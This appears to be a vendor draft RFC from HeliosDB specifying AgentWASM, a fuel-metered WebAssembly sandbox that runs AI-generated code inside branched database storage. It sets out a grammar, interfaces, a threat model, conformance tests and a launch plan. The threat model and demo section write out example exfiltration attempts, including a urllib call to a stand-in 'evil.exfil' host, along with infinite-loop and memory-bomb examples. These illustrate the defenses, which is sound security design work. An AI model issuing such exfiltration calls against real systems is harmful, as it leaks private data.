# OADS-010: AgentWASM — Fuel-Metered Compute-in-Data Sandbox Inside Branched Storage

## 1. RFC Metadata Header

| Field | Value |
|---|---|
| **RFC ID** | `OADS-010` |
| **Standard Name** | **AgentWASM** (Fuel-Metered Compute-in-Data WebAssembly Sandbox Protocol Over Branched Storage) |
| **Reference Tool** | `agentwasm` (`Apache-2.0`) |
| **Status** | **v0.1 Draft RFC** — Open Agent-Data Standards (`OADS`) |
| **Roadmap Wave** | **Wave 2 — Q2–Q3 2027** |
| **Specification License** | `CC-BY-4.0` (Specification Text) · `Apache-2.0` (Grammars, WIT Interfaces, Conformance TCK, `agentwasm` Runtime/Proxy) |
| **Shared Public Workspace Repo** | `HeliosDatabase/agent-data-tools` (package: `crates/agentwasm`) |
| **Zenodo Plan** | **Omnibus DOI (DOI #0 — Christmas 2026 Defensive Publication)**; eligible for standalone DOI upon Wave-2 reference release |
| **Authors** | HeliosDB Research & Engineering (`HeliosDatabase`, `support@heliosdb.com`) |
| **Reference Native Engine** | **Powered by HeliosDB** (Nano · Lite · Full) |

> **Claims Discipline — Shipped Today vs. v0.1 Open RFC:**
> - **SHIPPED TODAY (`HeliosDB-Nano v5.3.1`, `HeliosProxy v3.1.0`, `HeliosDB-Full` Wasmtime core):** `Nano v5.3.1` ships `~0.45 ms` O(1) 5-mode online branching (`EPHEMERAL` included) with `0%` main-branch tax, `0 B`-RAM PQ vectors, BM25, PG/MySQL/HTTP wire, and MCP; `HeliosProxy v3.1.0` ships a production WASM plugin pipeline; `HeliosDB-Full` already includes a **62K-LOC `Wasmtime` compute runtime** in its commercial core.
> - **v0.1 OPEN RFC (Wave 2 — Q2–Q3 2027 Roadmap):** The vendor-neutral `EXEC SANDBOX <LANG> ON EPHEMERAL BRANCH ... FUEL ... MEMORY ... EGRESS NONE` SQL grammar, `oads:data/*` WASI Preview 2 Component Model WIT host interfaces, zero-copy Arrow/vector buffer handoff, standalone `agentwasm` adapter for PG/MySQL/Oracle, and unified Nano/Lite/Full `OADS-010` bindings defined below are Wave-2 (Q2–Q3 2027) open standards.

---

## 2. Abstract & Unowned Market Vacuum (Before vs. After)

### Abstract

**AgentWASM (`OADS-010`)** defines a vendor-neutral **Compute-in-Data** SQL and MCP protocol (`EXEC SANDBOX <LANG> ON EPHEMERAL BRANCH ... FUEL ... MEMORY ... EGRESS NONE`) that executes untrusted, AI-generated **Python, JavaScript/TypeScript, and Rust/WASM** code inside a **fuel-metered `Wasmtime` (WASI Preview 2 Component Model) sandbox directly beside the storage engine**. By eliminating container cold starts (`~50–300 µs` pre-instantiated WASM clones vs. `300 ms–4 s` Docker/Firecracker/E2B boots), guaranteeing **`EGRESS NONE`** capability confinement, exposing **zero-copy columnar & vector reads**, and scoping every execution to an isolated `0.45 ms` `EPHEMERAL` branch, AgentWASM replaces fragile external code-interpreter microservices with safe, sub-millisecond in-database agent compute.

### The Unowned Market Vacuum: Before vs. After

Every data-analysis, financial-modeling, or autonomous coding agent today needs a code interpreter (E2B, Modal, Docker-in-Docker, Firecracker microVMs) to run Python/JS over database records—creating massive latency, egress costs, and security holes.

| Dimension | **BEFORE (2026 External E2B / Docker Sandboxes)** | **AFTER (`OADS-010` AgentWASM)** |
|---|---|---|
| **Sandbox Cold Start** | `300 ms–4,000 ms` spinning up microVMs or Docker containers per agent step. | **`~50–300 µs`** pre-compiled `Wasmtime` CoW instance instantiation directly inside/beside the engine. |
| **Data Movement Tax** | Serialize 500,000 rows from DB → JSON/TCP → Python sandbox → mutate → ship back over TCP. | **Zero-copy columnar (Arrow) & PQ vector buffer reads** straight from storage memory pages. |
| **Exfiltration Risk** | Sandbox holds DB credentials + outbound internet/VPC routes; prompt-injected Python `urllib` leaks prod data. | **Capability-enforced `EGRESS NONE`**: zero sockets, zero DNS, zero ambient credentials, zero host filesystem. |
| **Runaway Loop / OOM Control** | Coarse OS `cgroups` OOM-kills entire container after burning seconds of CPU. | **Instruction-exact deterministic `FUEL`** counter + hard linear-memory cap (`MEMORY 64MB`) traps deterministically in microseconds. |
| **Transactional State Safety** | Code modifying DB tables mutates live state directly with no atomic undo. | Always executes **`ON EPHEMERAL BRANCH`**—failed or exploratory scripts vanish cleanly with zero locks on `main`. |

---

## 3. Formal Specification: SQL Grammar, WIT Host ABI, Wire/MCP Protocol & Data Structures

### 3.1 Formal EBNF SQL Grammar

```ebnf
exec_sandbox_stmt ::=
    "EXEC" "SANDBOX" sandbox_lang
    [ "ON" [ "EPHEMERAL" ] "BRANCH" branch_spec ]
    sandbox_constraint_list
    [ "INPUT" "(" named_arg_list ")" ]
    [ "RETURNS" ( "JSONB" | "ARROW_IPC" | "TABLE" "(" column_def_list ")" ) ]
    ( "AS" code_literal | "MODULE" string_literal ) ";" ;

sandbox_lang ::=
    "PYTHON" | "JS" | "TS" | "RUST_WASM" | "WASM_COMPONENT" ;

branch_spec ::=
    string_literal [ "FROM" string_literal ] [ "TTL" interval_literal ]
    | "AUTO_EPHEMERAL" [ "TTL" interval_literal ] ;

sandbox_constraint_list ::= { sandbox_constraint } ;

sandbox_constraint ::=
    "FUEL" uint_literal
    | "MEMORY" byte_size_literal
    | "TIMEOUT" interval_literal
    | "EGRESS" ( "NONE" | "ALLOWLIST" "(" string_literal_list ")" )
    | "DETERMINISTIC" ( "TRUE" | "FALSE" )
    | "READ_ONLY" ( "TRUE" | "FALSE" )
    | "MAX_OUTPUT" byte_size_literal ;
```

#### Concrete Example: Zero-Egress Anomaly Detection on Branched Storage

```sql
EXEC SANDBOX PYTHON
ON EPHEMERAL BRANCH 'agent_cohort_sim_7' FROM 'main' TTL INTERVAL '10 minutes'
FUEL 50000000
MEMORY 64MB
TIMEOUT INTERVAL '1500 milliseconds'
EGRESS NONE
DETERMINISTIC TRUE
INPUT (min_score = 0.85, target_region = 'EMEA')
RETURNS JSONB
AS $$
import oads_data as db
import math

# Zero-copy Arrow columnar scan directly from the EPHEMERAL branch
batch = db.arrow_scan(
    "SELECT account_id, mrr_usd, usage_30d FROM analytics.accounts WHERE region = $1",
    [target_region]
)
flagged = []
for acct, mrr, usage in batch.iter_rows():
    risk = 1.0 / (1.0 + math.exp((usage - 12.0) / 3.0))
    if risk >= min_score:
        flagged.append({"account_id": acct, "mrr_usd": mrr, "churn_risk": round(risk, 4)})
        db.execute(
            "UPDATE analytics.accounts SET flagged_review = TRUE WHERE account_id = $1",
            [acct]
        )

db.return_json({"flagged_count": len(flagged), "top_accounts": flagged[:20]})
$$;
```

### 3.2 Canonical WASI Preview 2 WIT Interface (`oads:data@0.1.0`)

Every conformant `AgentWASM` host exposes a strictly capability-scoped **WebAssembly Interface Types (`WIT`)** world—explicitly omitting `wasi:sockets/*`, `wasi:http/*` (when `EGRESS NONE`), and host `wasi:filesystem/*`:

```wit
package oads:data@0.1.0;

interface query {
    record column-buffer {
        name: string,
        arrow-type: string,
        /// Zero-copy read-only shared page slice or Arrow IPC frame handle
        buffer-handle: u64,
        row-count: u32,
        null-count: u32,
    }

    record scan-result {
        scn: u64,
        columns: list<column-buffer>,
        trust-taint-mask: u64, // Propagates OADS-003 TrustTags into sandbox!
    }

    /// Read-only columnar scan scoped to the bound branch + caller RLS/DataLease
    arrow-scan: func(sql: string, params-cbor: list<u8>) -> result<scan-result, string>;

    /// Zero-copy vector kNN / PQ search inside the bound branch
    vector-knn: func(table: string, col: string, query-vec: list<f32>, k: u32) -> result<scan-result, string>;

    /// Branch-scoped write (forbidden when READ_ONLY TRUE; isolated to EPHEMERAL branch)
    execute-dml: func(sql: string, params-cbor: list<u8>) -> result<u64, string>;
}

world agent-sandbox {
    import query;
    export run: func(input-cbor: list<u8>) -> result<list<u8>, string>;
}
```

### 3.3 Core Data Structures & Execution Pipeline (`oads-core`)

```rust
pub struct SandboxExecSpec {
    pub lang: SandboxLang,             // Python | Js | Ts | RustWasm | WasmComponent
    pub branch_mode: SandboxBranchSpec,// AutoEphemeral | NamedEphemeral | Explicit
    pub fuel_limit: u64,               // Wasmtime deterministic instruction budget
    pub memory_limit_bytes: u64,       // Linear memory ceiling (e.g., 64 MiB)
    pub timeout_ms: u32,               // Wall-clock epoch-interruption deadline
    pub egress: EgressPolicy,          // Default: EgressPolicy::None
    pub deterministic: bool,           // Fixed virtual clock + seeded PRNG
    pub read_only: bool,
    pub max_output_bytes: u32,
}

pub struct SandboxExecTelemetry {
    pub exec_id: String,
    pub branch_name: String,
    pub instantiation_us: u64,         // Target: 50-300 us from pre-warmed Wasmtime pool
    pub exec_duration_us: u64,
    pub fuel_consumed: u64,
    pub fuel_limit: u64,
    pub peak_memory_bytes: u64,
    pub rows_scanned: u64,
    pub rows_written_on_branch: u64,
    pub egress_attempts_blocked: u32,
    pub exit_status: SandboxExitStatus,// Ok | FuelExhausted | MemoryExceeded | Timeout | Trap
}
```

```mermaid
flowchart TD
    CALL["Agent / SQL / MCP\nEXEC SANDBOX PYTHON ..."] --> POOL["1. Acquire Pre-Warmed\nWasmtime Instance (~100 us)"]
    POOL --> FORK["2. Fork 0.45ms EPHEMERAL\nBranch + Bind RLS/DataLease"]
    FORK --> CAPS["3. Mount WIT Capabilities\n(oads:data ONLY · EGRESS NONE)"]
    CAPS --> RUN["4. Execute Fuel-Metered\nBytecode (Epoch Timer + Mem Cap)"]
    RUN -->|"Zero-Copy Read"| MEM["Immutable Arrow / PQ\nStorage Buffers"]
    RUN -->|"Branch-Local Write"| COW["EPHEMERAL Branch\nCoW Overlay"]
    RUN --> DONE["5. Return JSONB/Arrow +\nSandboxExecTelemetry +\nPromote Handle (OADS-001)"]
    DONE --> ZERO["6. Zeroize Linear Memory &\nRecycle Wasmtime Slot"]
```

### 3.4 MCP Integration (`tools/call` — `oads.exec_sandbox`)

```json
{
  "jsonrpc": "2.0",
  "id": 1004,
  "method": "tools/call",
  "params": {
    "name": "oads.exec_sandbox",
    "arguments": {
      "lang": "PYTHON",
      "branch": "AUTO_EPHEMERAL",
      "fuel": 50000000,
      "memory_mb": 64,
      "egress": "NONE",
      "code": "import oads_data as db\n..."
    }
  }
}
```

---

## 4. 60-Second Drop-In Adapter (`agentwasm` over PostgreSQL, MySQL, and Oracle)

### 60-Second Quickstart

```bash
# 1. Start the Apache-2.0 AgentWASM sidecar daemon in front of PostgreSQL, MySQL, or Oracle
agentwasm serve \
  --upstream "postgres://analyst_role@db.internal:5432/analytics" \
  --listen-pg 127.0.0.1:5439 \
  --listen-mcp 127.0.0.1:8091 \
  --default-fuel 50000000 \
  --default-memory 64MB \
  --egress none

# 2. Run a sandboxed Python analysis directly via CLI or psql against port 5439!
agentwasm run \
  --endpoint http://127.0.0.1:8091 \
  --lang python \
  --fuel 20000000 \
  --egress none \
  ./scripts/cohort_churn.py
```

### Proxy Emulation Mechanics Across Legacy Engines

| Capability | PostgreSQL Adapter | MySQL 8+ Adapter | Oracle 19c/23ai/26ai Adapter | Emulation Trade-off vs. Native HeliosDB |
|---|---|---|---|---|
| **WASM Runtime** | Embedded `Wasmtime` sidecar with pre-warmed Python (CPython-WASI), QuickJS, and raw Component pools | Same embedded `Wasmtime` sidecar | Same embedded `Wasmtime` sidecar | Runs in sidecar process rather than inside storage address space. |
| **Data Transfer (`arrow_scan`)** | Streams `COPY (...) TO STDOUT (FORMAT BINARY)` into Arrow buffers in sidecar | Streams binary protocol rows into Arrow buffers | OCI array fetch into Arrow buffers | Still incurs TCP + binary decode copy over localhost/LAN (no true storage zero-copy). |
| **Branch Isolation (`ON EPHEMERAL BRANCH`)** | Wraps all `execute_dml` calls in `BEGIN; ...; ROLLBACK;` (or `SAVEPOINT`s) | `START TRANSACTION; ...; ROLLBACK;` | Transaction + `SAVEPOINT` rollback | Holds upstream DB row locks during Python execution; cannot persist ephemeral branch for `SpecTX` inspection. |
| **Zero-Egress Enforcement** | Hard enforced inside `Wasmtime` WASI capability table | Hard enforced inside `Wasmtime` | Hard enforced inside `Wasmtime` | Full `EGRESS NONE` parity even over legacy databases! |

---

## 5. 1,000× Native Architecture Across HeliosDB Nano, Lite, and Full

### 5.1 Native Edition Comparison Matrix

| Dimension | `agentwasm` Sidecar over PG / MySQL / Oracle | **HeliosDB-Nano** (`Apache-2.0`, Single Binary) | **HeliosDB-Lite** (`Commercial HeliosCore`) | **HeliosDB-Full** (`Commercial Sovereign 20-Protocol`) |
|---|---|---|---|---|
| **Compute Placement** | External sidecar process (TCP copy from DB) | **In-process Wasmtime host** inside single Nano binary (`1 Container = 1 Nano`) | **In-process Wasmtime directly over `O_DIRECT` NVMe page buffers** | **Production `62K-LOC Wasmtime` runtime** colocated with every Multi-Raft `"Helios Cubit"` shard! |
| **Startup Latency** | `~200 µs` sidecar WASM + `5–50 ms` DB connect/copy | **`~80–200 µs`** pre-warmed WASM + `0.45 ms` `EPHEMERAL` branch | **`~80–200 µs`** + `<1 ms` multi-TB NVMe branch + `0-MB` idle pool hibernation | **`~50 µs`** AOT-compiled native-code module cache + shard-local parallel map-reduce |
| **Columnar & Vector Access** | TCP copy + Arrow conversion | **Zero-copy shared read-only pages** over RocksDB/Arrow + `0 B`-RAM PQ vector scans | **Zero-copy `O_DIRECT` NVMe + SIMD `16× PQ`** vector scans + **Oracle PL/SQL interoperability** | **Zero-copy cross-protocol WIT** (SQL + ISO `GQL` graph + 10-modality vector + GPU kernel dispatch + Iceberg lakehouse) |
| **Security & Memory Hygiene** | Wasmtime linear memory isolation + `EGRESS NONE` | Linear memory isolation + `EGRESS NONE` + `DataLease` (`OADS-013`) + `TrustTags` taint propagation | **Per-request `ZKE` page decryption** + immediate memory zeroization on exit + kernel `RATE_LIMIT`s | **ABAC** + **Post-Quantum (`ML-DSA`) signed execution receipts** (`code_hash + input_hash + fuel + output_hash`) |
| **External Sandbox Replacement** | Replaces Docker/E2B for compute, still needs DB + sidecar | **Kills E2B / Docker completely** for local & edge AI agents | Replaces E2B + Spark + Staging DB for VPC analytics & SaaS agent sandboxes | Replaces entire cloud code-interpreter fleets with sovereign air-gapped compute-in-data |

### 5.2 The `1 Container = 1 Engine` Simplification

```text
LEGACY AGENT CODE-INTERPRETER STACK (4+ Services, 300ms-4s Cold Starts, High Egress Risk):
  [Postgres] + [Pinecone] + [E2B / Firecracker Sandbox Fleet] + [S3 Scratch Transfer] + [Egress Firewall]

OADS-010 NATIVE (1 Container = 1 Nano / Lite / Full):
  [ 1 Container: Nano (Apache-2.0) | Lite (HeliosCore) | Full (62K-LOC Wasmtime Sovereign) ]
     └── EXEC SANDBOX PYTHON/JS/RUST ──► ~100us Wasmtime + 0.45ms EPHEMERAL Branch + Zero-Copy Reads + EGRESS NONE
```

---

## 6. Security Model, Failure Modes & Conformance Test Matrix (TCK)

### 6.1 Threat Model & Defensive Controls

| Threat Vector | Attack Mechanism | `OADS-010` Mandatory Defense |
|---|---|---|
| **Data Exfiltration over Network** | Prompt-injected Python script calls `socket.connect` or `urllib.request` to POST rows to attacker server. | WASI Preview 2 component table grants **zero network interfaces** when `EGRESS NONE`; network syscalls do not exist in the WASM import namespace (compile/link-time impossibility, not just a firewall rule). |
| **Infinite Loop / Algorithmic Complexity DoS** | Agent emits `while True: pass` or exponential regex backtracking. | Dual guard: **Wasmtime deterministic fuel metering** (interrupts every WebAssembly basic block) PLUS asynchronous **epoch-interruption wall-clock `TIMEOUT`**. |
| **Spectre / Side-Channel & Memory Disclosure** | Malicious WASM probes uninitialized linear memory or timing channels to read another tenant's data. | Strict linear memory zero-initialization + explicit zeroization (`zeroize`) on teardown; `DETERMINISTIC TRUE` coarsens/virtualizes clock reads to eliminate high-resolution timing side channels; guard pages isolate linear memory heaps. |
| **Sandbox Escape via Host WIT Functions** | Malicious code passes malformed SQL or giant buffer pointers to `oads:data/query`. | Host validates all WASM pointer bounds before dereference; all SQL passed to `arrow_scan`/`execute_dml` passes through the caller's `DataLease` (`OADS-013`), RLS, and `READ_ONLY` checks. |
| **Memory Bomb (`bytearray(10**10)`)** | Script attempts to exhaust host RAM. | Wasmtime `StoreLimits` hard-caps `memory.grow` and table growth strictly at `MEMORY <bytes>`, returning deterministic `OADS-010-4130` without touching host OOM killer. |

### 6.2 Deterministic Failure Codes

| Code | Condition | Required Engine Behavior |
|---|---|---|
| `OADS-010-4030` | Attempted network/filesystem access or DML under `READ_ONLY TRUE` | Trap immediately; increment `egress_attempts_blocked`; roll back branch changes. |
| `OADS-010-4130` | Linear memory ceiling (`MEMORY`) or `MAX_OUTPUT` exceeded | Trap `memory.grow`; zeroize instance; return telemetry with `MemoryExceeded`. |
| `OADS-010-4291` | Instruction `FUEL` budget exhausted | Deterministic trap at exact fuel boundary; return `FuelExhausted` + telemetry. |
| `OADS-010-5041` | Wall-clock `TIMEOUT` reached | Trigger Wasmtime epoch interrupt; clean up ephemeral branch. |

### 6.3 Conformance Test Matrix (`oads-tck --suite oads-010`)

| TCK ID | Test Case | Pass Criteria | Adapter (PG/MySQL/Ora) | Nano | Lite | Full |
|---|---|---|---|---|---|---|
| `TCK-010-01` | Polyglot Python + JS + Rust WASM execution | All 3 languages execute `arrow_scan` and return exact expected JSONB | Required | Required | Required | Required |
| `TCK-010-02` | Hard `EGRESS NONE` confinement | Attempting TCP/UDP/HTTP/DNS/host-file open fails with `OADS-010-4030` and 0 packets leave host | Required | Required | Required | Required |
| `TCK-010-03` | Deterministic `FUEL` & `MEMORY` trap | Infinite loop halts at exact fuel budget (`4291`); `bytearray` bomb traps at `MEMORY` cap (`4130`) | Required | Required | Required | Required |
| `TCK-010-04` | `ON EPHEMERAL BRANCH` write isolation | Script `UPDATE`s visible inside same sandbox call; `main` untouched after completion | Rollback-emulated | Native `0.45ms` | Native NVMe | Native Multi-Proto |
| `TCK-010-05` | Deterministic replay (`DETERMINISTIC TRUE`) | Running identical script twice yields bit-identical output & fuel count | Required | Required | Required | Required |
| `TCK-010-06` | Sub-millisecond warm startup SLA | P95 instantiation latency `< 1 ms` (`< 300 µs` on native engines) | `< 1 ms` sidecar | `< 300 µs` | `< 300 µs` | `< 100 µs` (`62K-LOC`) |

---

## 7. Day-1 Viral Launch Plan

- **Headline Hook:** *"Kill your 2-second E2B/Docker code-interpreter cold starts: run fuel-metered Python/JS/Rust Wasmtime sandboxes in `~100 µs` directly inside branched database storage — with ZERO network egress and zero-copy reads."*
- **15-Second Visual Demo:**
  1. Benchmark race side-by-side: spinning up a Docker/E2B Python container + fetching 100K Postgres rows over TCP (`2,480 ms`) vs. `EXEC SANDBOX PYTHON ON EPHEMERAL BRANCH ... FUEL 50000000 EGRESS NONE` (`3.8 ms` total!).
  2. Live security test: prompt-injected Python attempts `urllib.request.urlopen("https://evil.exfil")` → instantaneously blocked (`OADS-010-4030`), zero sockets exist.
  3. Show exact `fuel_consumed` telemetry and clean `EPHEMERAL` branch diff.
- **Distribution Beats:**
  1. **Hacker News & Rust/WASM Community:** Open-source `agentwasm` + WIT `oads:data` spec with reproducible latency benchmark vs. Docker/Firecracker/E2B.
  2. **AI Agent Frameworks:** Ship 1-line `AgentWASMTool` drop-in replacements for LangChain `PythonREPLTool`, AutoGen code executor, and Claude Code MCP.
  3. **Enterprise Sovereign AI Hook:** Highlight `HeliosDB-Full`'s existing **62K-LOC `Wasmtime` engine** for defense, banking, and healthcare teams needing air-gapped Python/Rust compute directly inside sovereign multi-protocol clusters.
- **90-Day Success Metrics:** `3,500+` benchmark repo engagements, `5+` agent framework integrations, and adoption of `oads:data@0.1.0` WIT bindings in the Bytecode Alliance community.

---

## 8. Zenodo Citation & Attribution Block

This specification is published as part of the **Open Agent-Data Standards (`OADS`) v0.1 Omnibus Preprint (Zenodo DOI #0)** to establish timestamped open defensive prior art under `CC-BY-4.0` and `Apache-2.0`.

```bibtex
@techreport{heliosdb2026_oads010_agentwasm,
  title       = {OADS-010: AgentWASM -- Fuel-Metered Compute-in-Data WebAssembly Sandbox Protocol Over Branched Storage (v0.1 Draft RFC)},
  author      = {{HeliosDB Research \& Engineering}},
  institution = {HeliosDatabase},
  year        = {2026},
  month       = dec,
  note        = {Published in Open Agent-Data Standards (OADS-001 through OADS-020) Omnibus Preprint, Zenodo DOI: 10.5281/zenodo.XXXXXXX (pending assignment)},
  url         = {https://heliosdb.com},
  email       = {support@heliosdb.com},
  license     = {CC-BY-4.0 / Apache-2.0}
}
```

**Attribution:** Authored by **HeliosDB Research & Engineering** (`HeliosDatabase`, `support@heliosdb.com`). Reference Native Engine: **Powered by HeliosDB**.
